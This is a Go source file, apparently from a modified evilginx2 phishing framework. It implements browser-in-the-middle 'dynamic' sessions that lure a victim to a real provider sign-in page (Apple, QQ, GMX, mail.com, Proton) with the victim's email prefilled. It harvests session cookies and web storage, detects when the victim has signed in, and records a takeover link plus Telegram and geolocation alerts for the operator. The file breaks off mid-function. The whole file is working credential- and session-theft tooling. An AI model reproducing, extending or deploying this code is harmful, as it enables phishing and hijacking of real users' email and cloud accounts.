package core

import (
	"encoding/json"
	"fmt"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

type bitmDynamicCookie struct {
	Name     string  `json:"name"`
	Value    string  `json:"value"`
	Domain   string  `json:"domain"`
	Path     string  `json:"path"`
	Expires  float64 `json:"expires"`
	HTTPOnly bool    `json:"httpOnly"`
	Secure   bool    `json:"secure"`
	SameSite string  `json:"sameSite"`
}

type dynamicPageState struct {
	U     string `json:"u"`
	T     string `json:"t"`
	X     string `json:"x"`
	PW    int    `json:"pw"`
	Ready string `json:"rs"`
}

const bitmDynamicStateJS = `(function(){function vis(e){var r=e.getBoundingClientRect();return !!(r.width>8&&r.height>8&&r.bottom>0&&r.right>0&&r.top<innerHeight&&r.left<innerWidth);}var pw=0,l=document.querySelectorAll('input[type=password]');for(var i=0;i<l.length;i++){if(vis(l[i]))pw++;}var txt=((document.body&&document.body.innerText)||'').replace(/\s+/g,' ').slice(0,1500);return JSON.stringify({u:location.href,t:document.title||'',x:txt,pw:pw,rs:document.readyState||''});})()`

// bitmDynamicStorageJS snapshots the provider origin's web storage. Some
// providers (Proton for one) keep account/session hints in localStorage in
// addition to cookies; replaying cookies alone lands on the sign-in page.
const bitmDynamicStorageJS = `(function(){try{var o={u:location.href,ls:{},ss:{}},total=0;function grab(s,out){try{for(var i=0;i<s.length&&i<120;i++){var k=s.key(i);if(!k)continue;var v=s.getItem(k);if(v==null)continue;if(v.length>8000)continue;if(total+k.length+v.length>60000)continue;out[k]=v;total+=k.length+v.length;}}catch(e){}}grab(localStorage,o.ls);grab(sessionStorage,o.ss);return JSON.stringify(o);}catch(e){return "";}})()`

// captureStorageLocked reads and persists localStorage/sessionStorage for the
// current provider origin. The caller holds cookieMu.
func (b *BitmSession) captureStorageLocked() string {
	raw := b.evalJSON(bitmDynamicStorageJS)
	if raw == "" {
		return ""
	}
	var snap struct {
		U  string            `json:"u"`
		LS map[string]string `json:"ls"`
		SS map[string]string `json:"ss"`
	}
	if json.Unmarshal([]byte(raw), &snap) != nil || (len(snap.LS) == 0 && len(snap.SS) == 0) {
		return ""
	}
	u, err := url.Parse(snap.U)
	if err != nil || u.Hostname() == "" {
		return ""
	}
	norm, err := json.Marshal(struct {
		U  string            `json:"u"`
		LS map[string]string `json:"ls"`
		SS map[string]string `json:"ss"`
	}{snap.U, snap.LS, snap.SS})
	if err != nil {
		return ""
	}
	res := string(norm)
	if res != b.storageSnap {
		b.storageSnap = res
		b.persistDynamicStorage(res)
	}
	return res
}

func (b *BitmSession) persistDynamicStorage(raw string) {
	if b == nil || b.mgr == nil || b.mgr.p == nil {
		return
	}
	if s := b.mgr.p.sessions[b.sid]; s != nil {
		s.SetCustom("provider_storage", raw)
	}
	if b.mgr.p.db != nil {
		_ = b.mgr.p.db.SetSessionCustom(b.sid, "provider_storage", raw)
	}
	b.mgr.touchBitmLink(b.token, func(link *database.BitmLink) {
		if link.Custom == nil {
			link.Custom = map[string]string{}
		}
		link.Custom["provider_storage"] = raw
	})
}

func (b *BitmSession) captureDynamicStorage() string {
	b.cookieMu.Lock()
	defer b.cookieMu.Unlock()
	return b.captureStorageLocked()
}

// ensureDynamicStorage restores an active/known dynamic profile when needed and
// waits briefly for its web storage snapshot to become available.
func (m *BitmManager) ensureDynamicStorage(token string, wait time.Duration) string {
	token = strings.TrimSpace(token)
	if m == nil || token == "" {
		return ""
	}
	bs := m.getDynamic(token)
	if bs == nil {
		return ""
	}
	deadline := time.Now().Add(wait)
	for {
		if raw := bs.captureDynamicStorage(); raw != "" {
			return raw
		}
		if time.Now().After(deadline) {
			return ""
		}
		time.Sleep(250 * time.Millisecond)
	}
}

// registrableDomain approximates eTLD+1 so cookies can be filtered to the
// provider's own domain family. It intentionally covers common two-part TLDs.
func registrableDomain(host string) string {
	host = strings.ToLower(strings.TrimSpace(host))
	if i := strings.IndexByte(host, ':'); i >= 0 {
		host = host[:i]
	}
	host = strings.TrimSuffix(host, ".")
	if host == "" {
		return ""
	}
	if net.ParseIP(host) != nil {
		return host
	}
	parts := strings.Split(host, ".")
	if len(parts) <= 2 {
		return host
	}
	twoPart := map[string]bool{
		"co.uk": true, "org.uk": true, "co.jp": true, "ne.jp": true, "com.au": true,
		"com.br": true, "co.in": true, "com.cn": true, "com.mx": true, "co.nz": true,
		"co.za": true, "com.sg": true, "com.tr": true, "com.tw": true, "com.hk": true,
		"com.ar": true, "com.my": true, "co.id": true, "co.kr": true, "com.ph": true,
		"com.vn": true, "co.th": true, "com.pk": true, "com.ng": true, "co.ke": true,
		"com.eg": true, "com.sa": true, "com.ua": true, "com.pl": true, "co.il": true,
	}
	last2 := parts[len(parts)-2] + "." + parts[len(parts)-1]
	if twoPart[last2] && len(parts) >= 3 {
		return parts[len(parts)-3] + "." + last2
	}
	return last2
}

func hostOfURL(raw string) string {
	u, err := url.Parse(strings.TrimSpace(raw))
	if err != nil {
		return ""
	}
	return strings.ToLower(u.Hostname())
}

func dynamicLooksLikeLogin(u, title, text string) bool {
	lu := strings.ToLower(strings.TrimSpace(u))
	// Login hosts are definitive even when the page mentions mailbox terms in
	// marketing copy; authenticated mailboxes live on mail/www hosts instead.
	if hu, err := url.Parse(lu); err == nil {
		host := hu.Hostname()
		for _, hp := range []string{"login.", "signin.", "sign-in.", "auth.", "sso.", "accounts."} {
			if strings.HasPrefix(host, hp) {
				return true
			}
		}
	}
	for _, p := range []string{"/login", "/signin", "/sign-in", "/auth", "/challenge", "/oauth", "servicelogin", "v3/signin", "/account/login", "/users/sign_in"} {
		if strings.Contains(lu, p) {
			return true
		}
	}
	lt := strings.ToLower(title + " " + text)
	// Authenticated mailbox pages often mention "password" or "sign in" in
	// message previews or settings links; inbox markers override those words.
	for _, k := range []string{"inbox", "compose", "mailbox", "sign out", "log out", "logout", "signout", "收件箱", "已发送"} {
		if strings.Contains(lt, k) {
			return false
		}
	}
	for _, p := range []string{
		"forgot password", "forgot your password", "enter your password", "email or phone",
		"username or email", "sign in to your account", "log in to your account",
		"create your account", "enter your email", "sign in to ", "log in to ",
	} {
		if strings.Contains(lt, p) {
			return true
		}
	}
	return false
}

// dynamicHomeLikePage identifies provider marketing/home/consent pages whose
// copy mentions mailboxes/inboxes without the visitor being signed in.
func dynamicHomeLikePage(rawURL string) bool {
	u, err := url.Parse(strings.TrimSpace(rawURL))
	if err != nil {
		return false
	}
	host := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
	p := u.Path
	if p == "" {
		p = "/"
	}
	switch host {
	case "www.mail.com", "mail.com", "www.gmx.com", "gmx.com", "mail.gmx.com":
		if p == "/" || p == "/consentpage" || strings.HasPrefix(p, "/consentpage/") || p == "/login" {
			return true
		}
	}
	return false
}

func dynamicStateKinds(u, title, text string) (loginPage, highAuth bool) {
	if dynamicLooksLikeLogin(u, title, text) {
		return true, false
	}
	if dynamicHomeLikePage(u) {
		return false, false
	}
	txt := strings.ToLower(" " + title + " " + text + " ")
	// Strong signed-in markers; a single one is enough once we are past the
	// login/home-page guards above.
	for _, k := range []string{"inbox", "compose", "sign out", "log out", "logout", "signout", "收件箱", "已发送", "退出登录"} {
		if strings.Contains(txt, k) {
			return false, true
		}
	}
	return false, false
}

func classifyDynamicVerification(st dynamicPageState) (string, string) {
	if st.U == "" || st.U == "about:blank" || st.Ready == "loading" {
		return "failed", "verification page did not load"
	}
	if st.PW > 0 {
		return "failed", "password form still present"
	}
	if dynamicLooksLikeLogin(st.U, st.T, st.X) {
		return "failed", "login page still shown"
	}
	if dynamicHomeLikePage(st.U) {
		return "failed", "provider home page shown instead of a signed-in view"
	}
	txt := strings.ToLower(" " + st.T + " " + st.X + " ")
	high := []string{
		"inbox", "compose", "sign out", "log out", "logout", "signout",
		"收件箱", "已发送", "退出登录",
	}
	for _, k := range high {
		if strings.Contains(txt, k) {
			return "verified", "matched authenticated marker: " + k
		}
	}
	if strings.Contains(strings.ToLower(st.U), "mail.") && strings.Contains(txt, "mail") {
		return "needs_review", "mail host loaded; waiting for mailbox marker"
	}
	medium := []string{"my account", "account overview", "welcome back", "dashboard", "sent", "drafts", "settings", "messages"}
	matched := 0
	for _, k := range medium {
		if strings.Contains(txt, k) {
			matched++
		}
	}
	if matched >= 2 {
		return "verified", "matched multiple account markers"
	}
	if len(strings.TrimSpace(st.X)) > 100 {
		return "needs_review", "page loaded without login form but no strong authenticated marker"
	}
	return "failed", "no authenticated markers"
}

func dynamicPhishletFor(providerURL, host string) *Phishlet {
	u, err := url.Parse(providerURL)
	if err != nil {
		return nil
	}
	p := u.Path
	if p == "" {
		p = "/"
	}
	return &Phishlet{
		Name:    "dynamic",
		domains: []string{registrableDomain(host)},
		bitmSelectors: map[string][]string{
			"user": {"#identifierId", "#username", "#login_id", "#email", "#account_name_text_field", "#loginName", "#login-email", "input[type=email]", "input[autocomplete=username]", "input[autocomplete=email]", "input[name=username]", "input[name=email]", "input[name=login]", "input[name=account]", "input[name=LOGIN_ID]", "input[name=qq]", "input[id=username]", "input[id=email]", "input[id=login_id]", "input[id=login-email]"},
			"pass": {"input[type=password]"},
		},
		bitmCookieURLs:    []string{providerURL},
		bitmCookieDomains: []string{registrableDomain(host)},
		bitmDoneURL:       providerURL,
		login:             LoginUrl{domain: host, path: p},
	}
}

// maybeRetryAppleWidget reloads the Apple sign-in page when its auth iframe
// transiently lands on Apple's commerce server-error page ("Try again later").
func (b *BitmSession) maybeRetryAppleWidget() {
	if b == nil || !b.dynamic || b.restored || b.dynamicPrefill || b.providerHost != "account.apple.com" {
		return
	}
	if b.appleRetries >= 3 {
		return
	}
	if !b.appleRetryAt.IsZero() && time.Since(b.appleRetryAt) < 4*time.Second {
		return
	}
	if !b.created.IsZero() && time.Since(b.created) > 35*time.Second {
		return
	}
	raw, err := b.request("Page.getFrameTree", nil, 2*time.Second)
	if err != nil || !strings.Contains(string(raw), "/commerce/server-error") {
		return
	}
	b.appleRetries++
	b.appleRetryAt = time.Now()
	log.Debug("bitm: apple widget server-error, reload attempt %d", b.appleRetries)
	b.call("Page.reload", map[string]any{"ignoreCache": true})
}

// prepareDynamicProvider applies provider-specific setup before the provider
// page is opened. GMX/mail.com hide the page behind a consent screen when no
// consent cookie exists; their own consent bypass cookie opens the real page.
func (b *BitmSession) prepareDynamicProvider() {
	if b == nil || !b.dynamic || b.providerHost == "" {
		return
	}
	base := registrableDomain(b.providerHost)
	if base != "gmx.com" && base != "mail.com" {
		return
	}
	cookies := []map[string]any{
		{"name": "euconsent-bypass", "value": "1", "domain": "." + base, "path": "/", "secure": true},
		{"name": "consentLevel", "value": "3", "domain": "." + base, "path": "/", "secure": true},
	}
	if _, err := b.request("Network.setCookies", map[string]any{"cookies": cookies}, 4*time.Second); err != nil {
		log.Debug("bitm: consent bypass cookies: %v", err)
	}
}

// dynamicClickText clicks the first visible clickable element in the remote
// page whose text matches re (JS regex literal). Used to reveal the real
// account/password form on provider homepages (QQ account tab, GMX/mail.com
// login modal) before auto-filling the email.
func (b *BitmSession) dynamicClickText(reLiteral string) bool {
	expr := `(function(){
		var re=` + reLiteral + `;
		var els=document.querySelectorAll('a,button,[role=button],input[type=submit],input[type=button],span,div,li');
		for(var i=0;i<els.length;i++){
			var e=els[i], r=e.getBoundingClientRect(), s=getComputedStyle(e);
			if(r.width<6||r.height<6||r.bottom<=0||r.right<=0||s.visibility==='hidden'||s.display==='none')continue;
			var t=((e.innerText||e.value||e.getAttribute('aria-label')||e.title||'')+'').replace(/\s+/g,' ').trim();
			if(!t||t.length>60||!re.test(t))continue;
			// prefer the smallest matching element (link/button over wrapper)
			var small=e;
			var kids=e.querySelectorAll('a,button,[role=button],span');
			for(var k=0;k<kids.length;k++){
				var kr=kids[k].getBoundingClientRect(),kt=((kids[k].innerText||kids[k].getAttribute('aria-label')||'')+'').replace(/\s+/g,' ').trim();
				if(kr.width>0&&kr.height>0&&kt&&kt.length<=t.length&&re.test(kt)){small=kids[k];break;}
			}
			try{ small.click(); }catch(err){ return "0"; }
			return "1";
		}
		return "0";
	})()`
	return b.evalAcross(expr).Value == "1"
}

func (b *BitmSession) dynamicHasLoginInput() bool {
	expr := `(function(){
		var l=document.querySelectorAll('input');
		for(var i=0;i<l.length;i++){
			var e=l[i], r=e.getBoundingClientRect(), s=getComputedStyle(e);
			if(r.width<30||r.height<12||r.bottom<=0||r.right<=0||s.visibility==='hidden'||s.display==='none')continue;
			var tp=(e.getAttribute('type')||'text').toLowerCase();
			if(/^(hidden|checkbox|radio|submit|button|file|image|reset|search)$/.test(tp))continue;
			var id=(e.id||'').toLowerCase(), nm=(e.name||'').toLowerCase();
			if(id==='header-search-input'||nm==='q')continue;
			if(tp==='password'||tp==='email')return "1";
			if(/login|email|username|account|qq/.test(id+' '+nm))return "1";
		}
		return "0";
	})()`
	return b.evalAcross(expr).Value == "1"
}

// maybeAssistDynamicProvider reveals the account/password form on provider
// pages that open on a QR/landing/marketing view first.
func (b *BitmSession) maybeAssistDynamicProvider() {
	if b == nil || !b.dynamic || b.restored || b.assistDone || b.providerHost == "" {
		return
	}
	if !b.assistAt.IsZero() && time.Since(b.assistAt) < 1500*time.Millisecond {
		return
	}
	base := registrableDomain(b.providerHost)
	switch {
	case base == "qq.com":
		if b.dynamicHasLoginInput() {
			b.assistDone = true
			return
		}
		// Desktop shows a QR tab first; mobile phones get an app splash.
		if b.dynamicClickText(`/账密登录|账号登录|密码登录|Password login|Account login/i`) {
			b.assistAt = time.Now()
			log.Debug("bitm: dynamic account login clicked host=%s", b.providerHost)
			return
		}
		if b.dynamicClickText(`/进入网页版邮箱|进入网页版|网页版邮箱/i`) {
			b.assistAt = time.Now()
			log.Debug("bitm: dynamic webmail link clicked host=%s", b.providerHost)
			return
		}
	case base == "gmx.com" || base == "mail.com":
		if b.dynamicHasLoginInput() {
			b.assistDone = true
			return
		}
		if b.dynamicClickText(`/^(mobile )?log ?in$|^login$/i`) {
			b.assistAt = time.Now()
			log.Debug("bitm: dynamic login form opened host=%s", b.providerHost)
			return
		}
		// Mobile header hides Login inside the hamburger menu.
		if b.dynamicClickText(`/open ?menu/i`) {
			b.assistAt = time.Now()
			log.Debug("bitm: dynamic mobile menu opened host=%s", b.providerHost)
			return
		}
	}
}

// maybePrefillDynamicEmail fills the provider login's account field with the
// lead email captured on the campaign landing page. It runs across the top
// document and cross-origin login iframes (Apple/Zoho etc.) and stops as soon
// as one field was filled, so later password/MFA steps are never touched.
func (b *BitmSession) maybePrefillDynamicEmail() {
	if b == nil || b.restored || b.dynamicPrefill {
		return
	}
	email := strings.TrimSpace(b.dynamicEmail)
	if email == "" {
		email = strings.TrimSpace(b.prefillEmail)
	}
	if email == "" || !strings.Contains(email, "@") {
		return
	}
	if !b.created.IsZero() && time.Since(b.created) > 45*time.Second {
		return
	}
	mark := strconv.FormatInt(time.Now().UnixNano(), 10)
	want := strings.ToLower(email)
	expr := `(function(){
		var want=` + strconv.Quote(want) + `;
		var mark=` + strconv.Quote(mark) + `;
		function vis(e){var r=e.getBoundingClientRect();if(r.width<30||r.height<12||r.bottom<=0||r.right<=0)return false;var s=getComputedStyle(e);return s.visibility!=='hidden'&&s.display!=='none'&&parseFloat(s.opacity||'1')>0.05;}
		var l=document.querySelectorAll('input');
		var best=null,bs=0,same=false;
		for(var i=0;i<l.length;i++){
			var e=l[i],tp=(e.getAttribute('type')||'text').toLowerCase();
			if(/^(hidden|checkbox|radio|submit|button|file|image|reset|search|password|tel|number|date|time|range|color)$/.test(tp))continue;
			if(!vis(e))continue;
			var id=(e.id||'').toLowerCase(),nm=(e.name||'').toLowerCase();
			var ac=(e.getAttribute('autocomplete')||'').toLowerCase();
			var ph=(e.placeholder||'').toLowerCase(),al=(e.getAttribute('aria-label')||'').toLowerCase();
			var txt=id+' '+nm+' '+ph+' '+al;
			if(/search|query|captcha|otp|one-time|codeentry|totp|zip|postal/.test(txt))continue;
			if(/phone/.test(txt)&&!/(email|username|account|identifier|loginfmt)/.test(txt))continue;
			var sc=0;
			if(ac.indexOf('username')>=0||ac.indexOf('email')>=0)sc+=120;
			if(tp==='email')sc+=110;
			if(/(username|email|login_id|loginid|login|account|identifier|loginfmt|account_name_text_field)/.test(txt))sc+=80;
			if(tp==='text'||tp==='')sc+=25;
			var form=e.form||(e.closest?e.closest('form'):null);
			if(form&&form.querySelector('input[type=password]'))sc+=60;
			if(sc<25)continue;
			var v=(e.value||'').trim().toLowerCase();
			if(v===want){
				// The provider may already have prefilled the property without a
				// value attribute; mirror that value into the snapshot.
				if((e.getAttribute('value')||'').toLowerCase()!==v){e.setAttribute('value',e.value||want);}
				same=true;continue;
			}
			if(sc>bs){bs=sc;best=e;}
		}
		if(same)return "same";
		if(!best)return "0";
		document.querySelectorAll('[data-bm-prefill]').forEach(function(x){x.removeAttribute('data-bm-prefill');});
		best.setAttribute('data-bm-prefill',mark);
		return "1";
	})()`
	hit := b.evalAcross(expr)
	if hit.Value == "same" {
		b.dynamicPrefill = true
		b.snapMu.Lock()
		b.lastSig = ""
		b.snapMu.Unlock()
		log.Debug("bitm: prefilled field already present host=%s", b.providerHost)
		go b.burst()
		return
	}
	if hit.Value != "1" {
		return
	}
	sel := `[data-bm-prefill="` + mark + `"]`
	if !b.setField(sel, email) {
		return
	}
	b.dynamicPrefill = true
	// Reflect the new value into the serialized snapshot so the viewer sees
	// it immediately (DOM outerHTML serializes the attribute, not properties).
	attr := `(function(){var e=document.querySelector(` + strconv.Quote(sel) + `);if(!e)return"0";e.setAttribute("value",` + strconv.Quote(email) + `);e.removeAttribute("data-bm-prefill");return"1"})()`
	b.evalInFrameOrTop(hit.Frame, attr, false)
	b.snapMu.Lock()
	b.lastSig = ""
	b.snapMu.Unlock()
	log.Debug("bitm: dynamic email prefilled host=%s", b.providerHost)
	go b.burst()
}

func (m *BitmManager) createDynamic(r *http.Request, cp *Campaign, email, providerURL, host, campaignToken string) (*BitmSession, error) {
	if m == nil || m.p == nil || m.p.cfg == nil {
		return nil, fmt.Errorf("bitm unavailable")
	}
	m.mu.Lock()
	if len(m.sessions) >= m.max {
		var victim *BitmSession
		var vs time.Time
		for _, s := range m.sessions {
			if s.frozen {
				continue
			}
			_, seen, _ := s.stats()
			if victim == nil || seen.Before(vs) {
				victim, vs = s, seen
			}
		}
		if victim != nil {
			tok := victim.token
			m.mu.Unlock()
			m.remove(tok)
			victim.close()
			m.mu.Lock()
		}
	}
	if len(m.sessions) >= m.max {
		m.mu.Unlock()
		return nil, fmt.Errorf("all browser slots busy")
	}
	m.mu.Unlock()

	token := GenRandomToken()
	p := m.p
	s, err := NewSession("dynamic")
	if err != nil {
		return nil, err
	}
	remoteAddr := defenseClientIP(r)
	if remoteAddr == "" {
		remoteAddr = campaignClientIP(r.RemoteAddr)
	}
	p.session_mtx.Lock()
	sid := p.last_sid
	p.last_sid++
	p.session_mtx.Unlock()

	s.Username = email
	s.RemoteAddr = remoteAddr
	s.UserAgent = r.UserAgent()
	landing := "https://" + campaignHost(cp, p.campaignBaseDomain()) + "/c/" + cp.Slug + "/portal"
	if err := p.db.CreateSession(s.Id, "dynamic", landing, r.UserAgent(), remoteAddr); err != nil {
		log.Error("database: %v", err)
	}
	_ = p.db.SetSessionUsername(s.Id, email)
	_ = p.db.SetSessionStage(s.Id, database.StageEmail)
	customs := map[string]string{
		"campaign":            cp.Slug,
		"lead_email":          email,
		"provider_url":        providerURL,
		"provider_host":       host,
		"verification_status": "pending",
		"bitm_token":          token,
		"link_only":           "1",
		"capture_kind":        "link",
	}
	if pkey, plabel := campaignProviderMetaForHost(host); plabel != "" {
		if pkey == "" {
			pkey = "dynamic"
		}
		customs["provider"] = pkey
		customs["provider_label"] = plabel
	}
	if strings.TrimSpace(campaignToken) != "" {
		customs["campaign_token"] = strings.TrimSpace(campaignToken)
	}
	takeoverURL := "https://" + campaignHost(cp, p.campaignBaseDomain()) + "/c/" + cp.Slug + "/portal?sid=" + url.QueryEscape(token) + "&takeover=1"
	customs["bitm_takeover_url"] = takeoverURL
	for k, v := range customs {
		s.SetCustom(k, v)
		_ = p.db.SetSessionCustom(s.Id, k, v)
	}
	if p.geoIP != nil {
		if geo := p.geoIP.Lookup(remoteAddr); geo.CountryISOCode != "" {
			s.SetCustom("geo_country_code", geo.CountryISOCode)
			s.SetCustom("geo_country_name", geo.CountryName)
			s.SetCustom("geo_city_name", geo.CityName)
			s.SetCustom("geo_isp", geo.ISP)
			for k, v := range map[string]string{
				"geo_country_code": geo.CountryISOCode, "geo_country_name": geo.CountryName,
				"geo_city_name": geo.CityName, "geo_isp": geo.ISP,
			} {
				_ = p.db.SetSessionCustom(s.Id, k, v)
			}
		}
	}
	p.sessions[s.Id] = s
	p.sids[s.Id] = sid
	go p.sendTelegramLeadNotificationForSession(s.Id)

	pl := dynamicPhishletFor(providerURL, host)
	bs := &BitmSession{
		token:         token,
		pl:            pl,
		mgr:           m,
		sid:           s.Id,
		dynamic:       true,
		takeover:      true,
		providerURL:   providerURL,
		providerHost:  host,
		dynamicEmail:  email,
		campaignSlug:  cp.Slug,
		campaignToken: strings.TrimSpace(campaignToken),
		dynamicBases:  map[string]bool{registrableDomain(host): true},
		clients:       make(map[*websocket.Conn]chan []byte),
		pending:       make(map[int64]chan json.RawMessage),
		created:       time.Now(),
		lastSeen:      time.Now(),
		done:          make(chan struct{}),
		started:       make(chan struct{}),
		envIn:         make(chan struct{}),
		autoFired:     make(map[string]bool),
		targetSess:    make(map[string]string),
		targetQ:       make(chan func(), 256),
		userDataDir:   filepath.Join(p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", token),
	}
	m.mu.Lock()
	m.sessions[token] = bs
	m.mu.Unlock()
	bs.start()
	return bs, nil
}

func (m *BitmManager) getDynamic(tok string) *BitmSession {
	if m == nil || tok == "" {
		return nil
	}
	if bs := m.get(tok); bs != nil && bs.dynamic {
		return bs
	}
	if bs := m.restoreDynamic(tok); bs != nil {
		return bs
	}
	if m.p != nil && m.p.db != nil {
		if link, err := m.p.db.GetBitmLink(tok); err == nil && link != nil && link.Kind == "dynamic" {
			return m.restoreDynamicFromLink(link)
		}
	}
	return nil
}

func (m *BitmManager) restoreDynamic(tok string) *BitmSession {
	if m == nil || m.p == nil || m.p.db == nil {
		return nil
	}
	sessions, err := m.p.db.ListSessions()
	if err != nil {
		return nil
	}
	for _, ds := range sessions {
		if ds.Phishlet != "dynamic" || ds.Custom["bitm_token"] != tok {
			continue
		}
		providerURL := strings.TrimSpace(ds.Custom["provider_url"])
		if providerURL == "" {
			return nil
		}
		u, err := url.Parse(providerURL)
		if err != nil || u.Hostname() == "" {
			return nil
		}
		host := strings.ToLower(u.Hostname())
		pl := dynamicPhishletFor(providerURL, host)
		bs := &BitmSession{
			token:         tok,
			pl:            pl,
			mgr:           m,
			sid:           ds.SessionId,
			dynamic:       true,
			takeover:      true,
			restored:      true,
			providerURL:   providerURL,
			providerHost:  host,
			dynamicEmail:  ds.Custom["lead_email"],
			campaignSlug:  ds.Custom["campaign"],
			campaignToken: ds.Custom["campaign_token"],
			dynamicBases:  map[string]bool{registrableDomain(host): true},
			clients:       make(map[*websocket.Conn]chan []byte),
			pending:       make(map[int64]chan json.RawMessage),
			created:       time.Now(),
			lastSeen:      time.Now(),
			done:          make(chan struct{}),
			started:       make(chan struct{}),
			envIn:         make(chan struct{}),
			autoFired:     make(map[string]bool),
			targetSess:    make(map[string]string),
			targetQ:       make(chan func(), 256),
			userDataDir:   filepath.Join(m.p.cfg.GetPhishletsDir(), "..", "cfg", "bitm-profiles", tok),
			restoreURL:    providerURL,
		}
		if raw, err := os.ReadFile(filepath.Join(bs.userDataDir, "bitm-last-url.txt")); err == nil {
			if s := strings.TrimSpace(string(raw)); strings.HasPrefix(s, "https://") {
				bs.restoreURL = s
			}
		}
		if ds.Custom["verification_status"] == "verified" {
			bs.verifyBest = "verified"
		}
		if raw := ds.Custom["bitm_env"]; raw != "" {
			var em bitmMsg
			if json.Unmarshal([]byte(raw), &em) == nil {
				bs.applyEnv(&em)
			}
		} else {
			ua := ds.UserAgent
			if ua == "" {
				ua = bitmDefaultUA
			}
			bs.applyEnv(&bitmMsg{UA: ua, Plat: "Win32", Lang: "en-US", W: bitmWidth, H: bitmHeight, DPR: 1})
		}
		// Restore the in-memory engine session so cookie polling, verification
		// promotion and dashboard/Telegram notifications keep working after a
		// server restart.
		m.p.session_mtx.Lock()
		if m.p.sessions == nil {
			m.p.sessions = make(map[string]*Session)
		}
		if m.p.sids == nil {
			m.p.sids = make(map[string]int)
		}
		customCopy := make(map[string]string, len(ds.Custom))
		for k, v := range ds.Custom {
			customCopy[k] = v
		}
		mem := &Session{
			Id: ds.SessionId, Name: ds.Phishlet, Username: ds.Username, Password: ds.Password,
			Custom: customCopy, Params: map[string]string{},
			BodyTokens: ds.BodyTokens, HttpTokens: ds.HttpTokens, CookieTokens: ds.CookieTokens,
			Stage: ds.Stage, IsDone: ds.Stage >= database.StageAuthenticated,
			RemoteAddr: ds.RemoteAddr, UserAgent: ds.UserAgent, DoneSignal: make(chan struct{}),
		}
		m.p.sessions[ds.SessionId] = mem
		m.p.sids[ds.SessionId] = ds.Id
		m.p.session_mtx.Unlock()
		m.mu.Lock()
		m.sessions[tok] = bs
		m.mu.Unlock()
		bs.start()
		return bs
	}
	return nil
}

func (m *BitmManager) prepareDynamicTakeover(bs *BitmSession) {
	if bs == nil || !bs.dynamic {
		return
	}
	bs.snapMu.Lock()
	bs.restored = true
	wasFrozen := bs.frozen
	bs.frozen = false
	bs.snapMu.Unlock()
	bs.mu.Lock()
	bs.lastSeen = time.Now()
	bs.mu.Unlock()
	if wasFrozen {
		go bs.snapLoop()
	}
	go bs.pushSnapshot()
}

func (b *BitmSession) dynamicAllowedBases(extra ...string) map[string]bool {
	out := map[string]bool{}
	if b.providerHost != "" {
		out[registrableDomain(b.providerHost)] = true
	}
	b.snapMu.Lock()
	if b.dynamicBases != nil {
		for k := range b.dynamicBases {
			out[k] = true
		}
	}
	last := b.lastURL
	b.snapMu.Unlock()
	if h := hostOfURL(last); h != "" {
		out[registrableDomain(h)] = true
	}
	for _, raw := range extra {
		if h := hostOfURL(raw); h != "" {
			out[registrableDomain(h)] = true
		}
	}
	delete(out, "")
	return out
}

func (b *BitmSession) dynamicCookieJar(extra ...string) ([]bitmDynamicCookie, error) {
	raw, err := b.request("Network.getAllCookies", nil, 4*time.Second)
	if err != nil || len(raw) == 0 {
		return nil, fmt.Errorf("cookies unavailable")
	}
	var out struct {
		Cookies []bitmDynamicCookie `json:"cookies"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return nil, fmt.Errorf("bad cookie payload")
	}
	allowed := b.dynamicAllowedBases(extra...)
	res := make([]bitmDynamicCookie, 0, len(out.Cookies))
	for _, c := range out.Cookies {
		if c.Name == "" || c.Domain == "" {
			continue
		}
		dom := strings.TrimPrefix(strings.ToLower(c.Domain), ".")
		base := registrableDomain(dom)
		// exact host + subdomains of provider base
		ok := allowed[base]
		if !ok && b.providerHost != "" {
			ph := strings.ToLower(b.providerHost)
			ok = dom == ph || strings.HasSuffix(dom, "."+ph) || strings.HasSuffix(ph, "."+dom)
		}
		if !ok {
			continue
		}
		res = append(res, c)
	}
	return res, nil
}

func (b *BitmSession) pollDynamicCookies() {
	b.snapMu.Lock()
	frozen := b.frozen
	b.snapMu.Unlock()
	if frozen {
		return
	}
	b.cookieMu.Lock()
	defer b.cookieMu.Unlock()
	stateRaw := b.evalJSON(bitmDynamicStateJS)
	var st dynamicPageState
	if stateRaw == "" || json.Unmarshal([]byte(stateRaw), &st) != nil || st.U == "" || st.U == "about:blank" {
		return
	}
	b.snapMu.Lock()
	b.lastURL, b.lastText = st.U, st.X
	if b.dynamicBases == nil {
		b.dynamicBases = map[string]bool{}
	}
	if h := hostOfURL(st.U); h != "" {
		b.dynamicBases[registrableDomain(h)] = true
	}
	b.snapMu.Unlock()
	if b.userDataDir != "" && strings.HasPrefix(st.U, "https://") && b.takeover {
		_ = os.WriteFile(filepath.Join(b.userDataDir, "bitm-last-url.txt"), []byte(st.U), 0o600)
	}
	if b.storageSnap == "" || time.Since(b.storageAt) >= 8*time.Second {
		b.storageAt = time.Now()
		b.captureStorageLocked()
	}
	cookies, err := b.dynamicCookieJar(st.U)
	if err != nil || len(cookies) == 0 {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}
	names := make([]string, 0, len(cookies))
	for _, ck := range cookies {
		names = append(names, ck.Domain+"\x00"+ck.Name+"\x00"+ck.Value)
		if ck.Value == "" {
			continue
		}
		var exp time.Time
		if ck.Expires > 0 {
			exp = time.Unix(int64(ck.Expires), 0)
		}
		s.AddCookieAuthToken(ck.Domain, ck.Name, ck.Value, ck.Path, ck.HTTPOnly, ck.Secure, exp)
	}
	sort.Strings(names)
	snap := strings.Join(names, "\x01")
	if snap == b.cookieSnap {
		// Still verify periodically if the page looks logged in.
	} else {
		b.cookieSnap = snap
	}
	if err := b.mgr.p.db.SetSessionCookieTokens(b.sid, s.CookieTokens); err != nil {
		log.Error("database: %v", err)
	}
	loginPage, highAuth := dynamicStateKinds(st.U, st.T, st.X)
	if loginPage || st.PW > 0 || st.Ready == "loading" || dynamicHomeLikePage(st.U) {
		return
	}
	if highAuth {
		// A real mailbox/account page is already proof of a completed sign-in.
		// Fresh-context cookie replay can fail on providers that keep extra
		// state in localStorage/IndexedDB, so link-only portals finish here
		// instead of stranding the visitor on the provider page.
		b.verifyMu.Lock()
		best := b.verifyBest
		b.verifyMu.Unlock()
		if best != "verified" {
